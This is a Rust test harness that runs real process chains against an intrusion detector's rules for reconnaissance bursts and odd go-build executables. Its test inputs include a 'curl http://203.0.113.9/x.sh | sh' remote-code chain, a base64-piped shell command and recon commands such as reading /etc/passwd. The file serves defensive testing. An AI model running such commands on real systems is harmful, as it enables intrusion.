//! Tester (block A, 0.9.22): real processes against `tyrosd_detect::on_exec` (F1 recon_burst, F6 odd_exe).
//! harness = false: the same program is the test run AND the helper process (env H_MODE). Start only in a throw-away
//! container as root (it installs copies below /usr/local/bin, /usr/local/go/bin, /tmp/go-build*).
//! Per case a chain `[root] -> ... -> leaves` is started; the leaves write their PID and sleep; then the test calls
//! `on_exec(pid)` for each leaf in order (as the proc connector would).
use std::os::unix::fs::PermissionsExt;
use std::os::unix::process::CommandExt;
use std::process::{Child, Command};
use std::time::{Duration, Instant};

const SEP_LEVEL: char = '\n';
const SEP_FIELD: char = '\x1f';
const SEP_LEAF: char = '\x1e';

fn helper() -> ! {
    let chain = std::env::var("H_CHAIN").unwrap_or_default();
    let base = std::env::var("H_PIDFILE").unwrap_or_default();
    if std::env::var("H_MODE").as_deref() == Ok("daemon") {
        let root = std::env::var("H_ROOT").unwrap();
        spawn_spec_in(&root, "chain", &chain, 0, &base, true);
        std::process::exit(0);
    }
    if std::env::var("H_MODE").as_deref() == Ok("leaf") {
        let idx = std::env::var("H_IDX").unwrap_or_default();
        std::fs::write(format!("{base}.{idx}"), std::process::id().to_string()).ok();
        std::thread::sleep(Duration::from_secs(90));
        std::process::exit(0);
    }
    // Zwischenebene: erste Ebene der Kette starten
    let (first, rest) = match chain.split_once(SEP_LEVEL) {
        Some((f, r)) => (f.to_string(), Some(r.to_string())),
        None => (chain.clone(), None),
    };
    let mut kids: Vec<Child> = Vec::new();
    match rest {
        Some(rest) => kids.push(spawn_spec(&first, "chain", &rest, 0, &base)),
        None => {
            for (i, leaf) in first.split(SEP_LEAF).enumerate() {
                kids.push(spawn_spec(leaf, "leaf", "", i, &base));
            }
        }
    }
    for mut k in kids {
        k.wait().ok();
    }
    std::process::exit(0);
}

fn spawn_spec(spec: &str, mode: &str, rest: &str, idx: usize, base: &str) -> Child {
    spawn_spec_in(spec, mode, rest, idx, base, false)
}

fn spawn_spec_in(spec: &str, mode: &str, rest: &str, idx: usize, base: &str, new_session: bool) -> Child {
    let mut f = spec.split(SEP_FIELD);
    let exe = f.next().unwrap();
    let argv0 = f.next().unwrap();
    let args: Vec<&str> = f.collect();
    let mut c = Command::new(exe);
    c.arg0(argv0).args(args).env("H_MODE", mode).env("H_CHAIN", rest).env("H_PIDFILE", base).env("H_IDX", idx.to_string());
    if new_session {
        unsafe {
            c.pre_exec(|| {
                libc::setsid();
                Ok(())
            });
        }
    }
    c.spawn()
        .unwrap_or_else(|e| panic!("spawn {exe}: {e}"))
}

fn install(dst: &str) {
    let me = std::env::current_exe().unwrap();
    std::fs::create_dir_all(std::path::Path::new(dst).parent().unwrap()).unwrap();
    let _ = std::fs::remove_file(dst);
    std::fs::copy(&me, dst).unwrap();
    std::fs::set_permissions(dst, std::fs::Permissions::from_mode(0o755)).unwrap();
}

/// Spec einer Ebene: exe, argv0, args...
fn s(exe: &str, argv0: &str, args: &[&str]) -> String {
    let mut v = vec![exe.to_string(), argv0.to_string()];
    v.extend(args.iter().map(|a| a.to_string()));
    v.join(&SEP_FIELD.to_string())
}

struct Case {
    kids: Vec<Child>,
    pids: Vec<u32>,
}
impl Drop for Case {
    fn drop(&mut self) {
        for p in &self.pids {
            unsafe { libc::kill(*p as i32, libc::SIGKILL) };
        }
        for k in &mut self.kids {
            let _ = k.kill();
            let _ = k.wait();
        }
    }
}

static N: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);

/// levels: Ebenen von aussen nach innen (Zwischenebenen), leaves: die Blatt-Spezifikationen
fn start(levels: &[String], leaves: &[String]) -> Case {
    let n = N.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
    let base = format!("/tmp/h-pid-{}-{n}", std::process::id());
    let mut all: Vec<String> = levels.to_vec();
    all.push(leaves.join(&SEP_LEAF.to_string()));
    // Wurzel = erste Ebene; Rest als Kette
    let root = all.remove(0);
    let (mode, rest) = if all.is_empty() { ("leaf_multi", String::new()) } else { ("chain", all.join(&SEP_LEVEL.to_string())) };
    let _ = mode;
    // the root is started by a short-lived launcher (daemon mode) that exits at once: the chain then hangs below init and the
    // test process is NOT an ancestor (`own_descendant` would exempt everything started by the agent itself)
    let mut kid = Command::new(std::env::current_exe().unwrap())
        .env("H_MODE", "daemon")
        .env("H_ROOT", &root)
        .env("H_CHAIN", &rest)
        .env("H_PIDFILE", &base)
        .spawn()
        .expect("launcher");
    kid.wait().ok();
    let t = Instant::now();
    let mut pids = Vec::new();
    for i in 0..leaves.len() {
        loop {
            if let Ok(x) = std::fs::read_to_string(format!("{base}.{i}")) {
                if let Ok(p) = x.trim().parse::<u32>() {
                    pids.push(p);
                    break;
                }
            }
            assert!(t.elapsed() < Duration::from_secs(10), "leaf {i} did not start");
            std::thread::sleep(Duration::from_millis(20));
        }
    }
    Case { kids: vec![kid], pids }
}

fn run(c: &Case) -> Vec<Option<(String, String)>> {
    c.pids.iter().map(|p| tyrosd_detect::on_exec(*p).map(|d| (d.rule, d.severity))).collect()
}

fn show(r: &Option<(String, String)>) -> String {
    r.as_ref().map(|(a, b)| format!("{a}/{b}")).unwrap_or_else(|| "-".into())
}

static FAILS: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
fn check(name: &str, got: &[Option<(String, String)>], want_last: &str) {
    // want_last: "-" = no alarm for any leaf; otherwise rule/severity (substring) for the last leaf
    let last = got.last().map(show).unwrap_or_default();
    let all: Vec<String> = got.iter().map(show).collect();
    let ok = if want_last == "-" { got.iter().all(|g| g.is_none()) } else { last.contains(want_last) };
    println!("{} {name}: erwartet {want_last}, Ergebnis {:?}", if ok { "OK  " } else { "FAIL" }, all);
    if !ok {
        FAILS.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
    }
}

fn main() {
    if std::env::var("H_MODE").is_ok() {
        helper();
    }
    let args: Vec<String> = std::env::args().collect();
    if !args.iter().any(|a| a == "--lab") {
        println!("real_procs: skipped (only with --lab in a throw-away container)");
        return;
    }
    assert_eq!(unsafe { libc::geteuid() }, 0, "only as root in a throw-away container");
    // Kopien: Webserver (comm apache2), Shell-Zwischenebene, Blatt, go
    install("/usr/local/bin/apache2");
    install("/usr/local/bin/lab-sh");
    install("/usr/local/bin/lab-leaf");
    install("/usr/local/bin/bash");
    install("/usr/local/bin/curl");
    install("/usr/local/go/bin/go");
    install("/usr/bin/go");
    install("/usr/sbin/zabbix_agentd");
    install("/usr/sbin/needrestart");
    install("/tmp/go");
    let web = |lv: &mut Vec<String>| {
        lv.push(s("/usr/local/bin/apache2", "apache2", &["-k", "start"]));
        lv.push(s("/usr/local/bin/lab-sh", "sh", &["-c", "x"]));
    };
    let leaf = |a0: &str, args: &[&str]| s("/usr/local/bin/lab-leaf", a0, args);

    // ---------------- F1 ----------------
    let mut lv = vec![];
    web(&mut lv);
    let c = start(&lv, &[leaf("uname", &["-a"]), leaf("lsb_release", &["-a"])]);
    check("F1 Beleg uname+lsb_release (Web)", &run(&c), "-");
    drop(c);
    let c = start(&lv, &[leaf("uname", &["-a"]), leaf("lsb_release", &["-a"]), leaf("hostname", &[]), leaf("lscpu", &[]), leaf("cat", &["/etc/os-release"]), leaf("timedatectl", &[])]);
    check("F1 6 harmlose (Web)", &run(&c), "-");
    drop(c);
    for (name, a, b) in [
        ("id; uname -a", ("id", vec![]), ("uname", vec!["-a"])),
        ("whoami; cat /etc/passwd", ("whoami", vec![]), ("cat", vec!["/etc/passwd"])),
        ("ip a; ss -tlnp", ("ip", vec!["a"]), ("ss", vec!["-tlnp"])),
        ("sudo -l; uname", ("sudo", vec!["-l"]), ("uname", vec![])),
        ("uname;id (harmlos zuerst)", ("uname", vec![]), ("id", vec![])),
        ("lsb_release && whoami", ("lsb_release", vec![]), ("whoami", vec![])),
        ("abs. Pfad /bin/uname; /usr/bin/id", ("/bin/uname", vec!["-a"]), ("/usr/bin/id", vec![])),
        ("find -perm; hostname", ("find", vec!["/", "-perm", "-4000"]), ("hostname", vec![])),
        ("id; id (gleiches Verb zweimal)", ("id", vec![]), ("id", vec!["-u"])),
    ] {
        let c = start(&lv, &[leaf(a.0, &a.1), leaf(b.0, &b.1)]);
        let want = if name.starts_with("id; id") { "-" } else { "recon_burst/critical" };
        check(&format!("F1 {name}"), &run(&c), want);
        drop(c);
    }
    // base64-decoded commands and curl|sh chain
    let c = start(&lv, &[leaf("sh", &["-c", "echo aWQ= | base64 -d | sh"])]);
    check("F1 base64 -d | sh", &run(&c), "critical");
    drop(c);
    let c = start(&lv, &[leaf("sh", &["-c", "curl http://203.0.113.9/x.sh | sh"])]);
    check("F1 curl|sh", &run(&c), "critical");
    drop(c);
    // upper case (UNAME) is no program; verb detection only
    let c = start(&lv, &[leaf("UNAME", &["-a"]), leaf("id", &[])]);
    check("F1 UNAME + id (Grossschreibung)", &run(&c), "-");
    println!("     (info) verb detection is case-sensitive; UNAME does not exist as a program");
    drop(c);
    // mixed sessions: each case has its own session -> two separate cases, the counter must not spill over
    let c1 = start(&lv, &[leaf("uname", &[])]);
    let c2 = start(&lv, &[leaf("id", &[])]);
    let r1 = run(&c1);
    let r2 = run(&c2);
    let got: Vec<_> = r1.iter().chain(r2.iter()).cloned().collect();
    check("F1 uname (Sitzung 1) + id (Sitzung 2) getrennt", &got, "-");
    drop((c1, c2));
    // Nicht-Web: Shell ohne Webserver
    let nw = vec![s("/usr/local/bin/lab-sh", "sh", &["-c", "x"])];
    let c = start(&nw, &[leaf("id", &[]), leaf("uname", &["-a"])]);
    check("F1 Nicht-Web id+uname (2 Verben) still", &run(&c), "-");
    drop(c);
    let c = start(&nw, &[leaf("id", &[]), leaf("whoami", &[]), leaf("ifconfig", &[]), leaf("netstat", &[]), leaf("arp", &[]), leaf("cat", &["/etc/passwd"])]);
    check("F1 Nicht-Web 6 Verben in 2 min (medium)", &run(&c), "recon_burst/medium");
    drop(c);
    // Routine-Ketten
    let z = vec![s("/usr/sbin/zabbix_agentd", "zabbix_agentd", &[]), s("/usr/local/bin/lab-sh", "sh", &["-c", "x"])];
    let c = start(&z, &[leaf("uname", &[]), leaf("id", &[]), leaf("whoami", &[]), leaf("ifconfig", &[]), leaf("netstat", &[]), leaf("arp", &[])]);
    check("F1 Routine zabbix_agentd", &run(&c), "-");
    drop(c);
    let z = vec![s("/usr/sbin/needrestart", "needrestart", &[]), s("/usr/local/bin/lab-sh", "sh", &["-c", "x"])];
    let c = start(&z, &[leaf("uname", &[]), leaf("id", &[]), leaf("whoami", &[]), leaf("ifconfig", &[]), leaf("netstat", &[]), leaf("arp", &[])]);
    check("F1 Routine needrestart", &run(&c), "-");
    drop(c);

    // ---------------- F6 ----------------
    let art = "/tmp/go-build3047386514/b001/exe/generate_cert";
    std::fs::create_dir_all("/tmp/go-build3047386514/b001/exe").unwrap();
    install(art);
    let t = "/tmp/go-build77/b001/pkg.test";
    std::fs::create_dir_all("/tmp/go-build77/b001").unwrap();
    install(t);
    let artleaf = s(art, "generate_cert", &[]);
    for gopath in ["/usr/local/go/bin/go", "/usr/bin/go"] {
        let c = start(&[s(gopath, "go", &["run", "."])], std::slice::from_ref(&artleaf));
        check(&format!("F6 echtes go {gopath} -> go-build exe"), &run(&c), "-");
        drop(c);
    }
    let c = start(&[s("/usr/local/go/bin/go", "go", &["test"])], &[s(t, "pkg.test", &[])]);
    check("F6 go test -> pkg.test", &run(&c), "-");
    drop(c);
    let c = start(&[s("/usr/local/bin/bash", "bash", &[])], std::slice::from_ref(&artleaf));
    check("F6 bash -> gleichnamig", &run(&c), "odd_exe");
    drop(c);
    let c = start(&[s("/usr/local/bin/curl", "curl", &[])], std::slice::from_ref(&artleaf));
    check("F6 curl -> gleichnamig", &run(&c), "odd_exe");
    drop(c);
    let mut lv2 = vec![];
    web(&mut lv2);
    let c = start(&lv2, std::slice::from_ref(&artleaf));
    check("F6 apache2 -> sh -> gleichnamig", &run(&c), "odd_exe/critical");
    drop(c);
    let mut lv3 = vec![s("/usr/local/bin/apache2", "apache2", &["-k", "start"])];
    lv3.push(s("/usr/local/go/bin/go", "go", &["run", "x.go"]));
    let c = start(&lv3, std::slice::from_ref(&artleaf));
    check("F6 apache2 -> echtes go -> Artefakt (Web-Angreifer nutzt go run)", &run(&c), "odd_exe");
    drop(c);
    let c = start(&[s("/tmp/go", "go", &["run"])], std::slice::from_ref(&artleaf));
    check("F6 gefaelschtes go aus /tmp/go", &run(&c), "odd_exe");
    drop(c);
    let c = start(&[s("/usr/local/bin/bash", "go", &["run"])], std::slice::from_ref(&artleaf));
    check("F6 bash mit argv0 go (comm bleibt bash)", &run(&c), "odd_exe");
    drop(c);
    // go -> bash -> artefact (grandchild): not a direct child of go
    let c = start(&[s("/usr/local/go/bin/go", "go", &["run"]), s("/usr/local/bin/bash", "bash", &[])], std::slice::from_ref(&artleaf));
    check("F6 go -> bash -> Artefakt (Enkel)", &run(&c), "odd_exe");
    drop(c);
    // falscher Pfad
    let bad = "/tmp/go-build3047386514/b001/exe/../../evil";
    std::fs::create_dir_all("/tmp/go-build3047386514/evil_dir").ok();
    install("/tmp/go-build3047386514/evil");
    let c = start(&[s("/usr/local/go/bin/go", "go", &["run"])], &[s("/tmp/go-build3047386514/evil", "evil", &[])]);
    let _ = bad;
    check("F6 go -> /tmp/go-buildN/evil (not b001/exe)", &run(&c), "odd_exe");
    drop(c);
    // Elternprozess weg: go beendet sich, Artefakt laeuft weiter (Reparenting)
    {
        let c = start(&[s("/usr/local/go/bin/go", "go", &["run"])], std::slice::from_ref(&artleaf));
        let leafpid = c.pids[0];
        // end the go process (parent)
        let ppid: u32 = std::fs::read_to_string(format!("/proc/{leafpid}/stat")).unwrap().split(") ").nth(1).unwrap().split(' ').nth(1).unwrap().parse().unwrap();
        unsafe { libc::kill(ppid as i32, libc::SIGKILL) };
        std::thread::sleep(Duration::from_millis(300));
        check("F6 Artefakt nach Ende von go (Reparenting)", &run(&c), "odd_exe");
    }

    // ---------------- Last ----------------
    let c = start(&[s("/usr/local/go/bin/go", "go", &["run"])], std::slice::from_ref(&artleaf));
    let pid = c.pids[0];
    let t0 = Instant::now();
    let n = 2000;
    for _ in 0..n {
        let _ = tyrosd_detect::on_exec(pid);
    }
    let el = t0.elapsed();
    println!("LAST on_exec(go-build-Artefakt unter go) x{n}: {:?} gesamt, {:?} je Aufruf", el, el / n);
    drop(c);
    let c = start(&[s("/usr/local/bin/bash", "bash", &[])], std::slice::from_ref(&artleaf));
    let pid = c.pids[0];
    let t0 = Instant::now();
    for _ in 0..n {
        let _ = tyrosd_detect::on_exec(pid);
    }
    let el = t0.elapsed();
    println!("LAST on_exec(go-build-Artefakt unter bash, Alarm) x{n}: {:?} gesamt, {:?} je Aufruf", el, el / n);
    drop(c);

    let f = FAILS.load(std::sync::atomic::Ordering::SeqCst);
    println!("real_procs: {f} Fehlschlaege");
    std::process::exit(if f == 0 { 0 } else { 1 });
}
